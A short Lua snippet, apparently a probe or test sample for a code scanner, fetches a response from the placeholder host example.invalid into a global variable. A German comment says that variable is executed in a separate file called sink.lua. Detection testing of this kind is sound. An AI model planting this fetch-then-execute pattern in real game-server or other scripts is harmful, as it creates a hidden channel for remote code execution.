-- Probe: Antwort landet in einer globalen Variable, ausgefuehrt wird sie in sink.lua
PerformHttpRequest('https://example.invalid/update', function(code, body)
    PendingUpdate = body
end)
